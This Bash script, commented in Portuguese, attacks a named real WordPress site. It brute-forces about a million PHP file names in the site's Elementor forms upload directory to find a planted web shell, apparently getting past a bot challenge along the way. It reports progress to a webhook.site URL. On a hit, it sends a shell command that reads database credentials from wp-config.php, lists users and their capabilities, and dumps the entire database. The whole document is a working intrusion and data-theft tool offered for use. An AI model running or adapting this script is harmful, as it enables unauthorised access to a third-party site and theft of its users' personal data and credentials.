#!/usr/bin/env bash
# sweep5 - A varredura definitiva: unlock (ext.js) + calib + shuffle 1M por ancora + beacons + dump on hit.
# Motor: k.cfg + curl -Z P16. Re-unlock a cada 2048 draws. Beacon s5-* no webhook.site.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
WH="https://webhook.site/f8908dc3-219f-4545-bb40-9ef0285c80ad"
OUT=/tmp/rvgs5; mkdir -p "$OUT"
IDX="${1:-0}"
PFXS=(6b181bf0 6b181c03 6b17beec)
PFX="${PFXS[$IDX]}"
N=1000000
TBUDGET=2800
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/s5.log"; }
beacon(){ curl -s --max-time 10 -X POST -H 'Content-Type: text/plain' --data-binary "$*" "$WH" -o /dev/null 2>/dev/null; }
unlock(){ curl -s --max-time 15 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" -o "$OUT/ext.js" 2>/dev/null; }

log "=== S5 START idx=$IDX pfx=$PFX ==="
beacon "s5-start idx=$IDX pfx=$PFX ts=$(date -u +%s)"
unlock
pi=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 25 -A "$UA" "${FORMS}index.php/")
pd=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 25 -A "$UA" "${FORMS}deadbeef0.php/")
log "calib: existe=$pi ausente=$pd"
beacon "s5-calib idx=$IDX existe=$pi ausente=$pd"
if [[ "$pi" != "200" || "$pd" != "404" ]]; then log "CALIB RUIM - abort"; beacon "s5-dead idx=$IDX existe=$pi ausente=$pd"; exit 1; fi

# gera + embaralha o espaco 0..999999
awk -v p="$PFX" -v f="$FORMS" 'BEGIN{for(i=0;i<1000000;i++) printf "%s%s%05x.php/\n", f, p, i}' > "$OUT/urls.txt"
shuf "$OUT/urls.txt" -o "$OUT/urls_sh.txt"
log "urls embaralhadas ($N)"

hitUrl=""; hitBody=""
drawn=0; t0=$(date +%s)
lo=0
while (( lo < N )); do
  el=$(( $(date +%s) - t0 )); (( el > TBUDGET )) && { log "orcamento estourado ($el s)"; break; }
  hi=$((lo+16)); (( hi > N )) && hi=$N
  sed -n "$((lo+1)),$((hi))p" "$OUT/urls_sh.txt" | awk '{printf "url = \"%s\"\n", $0}' > "$OUT/k.cfg"
  res=$(curl -s -Z --parallel-max 16 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null)
  c200=0; c404=0; r403=0; r000=0
  while IFS= read -r ln; do
    [[ "$ln" =~ ^[0-9]{3}\  ]] || continue
    drawn=$((drawn+1)); code="${ln%% *}"; u="${ln#* }"
    case "$code" in
      200) c200=$((c200+1));
        if [[ -z "$hitUrl" ]]; then
          b2=$(curl -s --max-time 20 -A "$UA" "$u" | head -c 2000)
          if [[ "$b2" == *"RVG-POC"* ]]; then hitUrl="$u"; hitBody="$b2"; fi
        fi;;
      404) c404=$((c404+1));;
      403) r403=$((r403+1));;
      000) r000=$((r000+1));;
    esac
  done <<< "$res"
  lo=$hi
  if (( drawn % 2048 < 16 )); then
    el=$(( $(date +%s) - t0 )); rate=0; (( el > 0 )) && rate=$(awk "BEGIN{printf \"%.1f\", $drawn/$el}")
    log "drawn=$drawn 200=$c200 404=$c404 r403=$r403 r000=$r000 rate=${rate}/s"
    beacon "s5-prog idx=$IDX drawn=$drawn 200=$c200 404=$c404 r403=$r403 r000=$r000 rate=$rate"
    unlock
  fi
  [[ -n "$hitUrl" ]] && break
done

if [[ -n "$hitUrl" ]]; then
  log "HIT CONFIRMADO $hitUrl (drawn=$drawn)"
  beacon "s5-HIT idx=$IDX url=$hitUrl drawn=$drawn"
  cat > "$OUT/dumpcmd.txt" <<'DUMPEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
DUMPEOF
  log "dump ?c= (max 300s)..."
  curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/rvg_dump_raw.txt"
  nb=$(wc -c < "$OUT/rvg_dump_raw.txt")
  log "dump ?c=: $nb bytes"
  beacon "s5-dumpc idx=$IDX bytes=$nb"
  if ! grep -q "== DUMP ==" "$OUT/rvg_dump_raw.txt"; then
    log "fallback ?d=1 (mysqli)"
    curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "d=1" -o "$OUT/rvg_dump_raw.txt"
    nb=$(wc -c < "$OUT/rvg_dump_raw.txt")
    log "dump mysqli: $nb bytes"
    beacon "s5-dumpd idx=$IDX bytes=$nb"
  fi
  beacon "s5-done idx=$IDX url=$hitUrl ts=$(date -u +%s)"
  log "===== S5 FECHADO (HIT) ====="
else
  log "S5 ALLMISS idx=$IDX pfx=$PFX drawn=$drawn"
  beacon "s5-allmiss idx=$IDX pfx=$PFX drawn=$drawn"
fi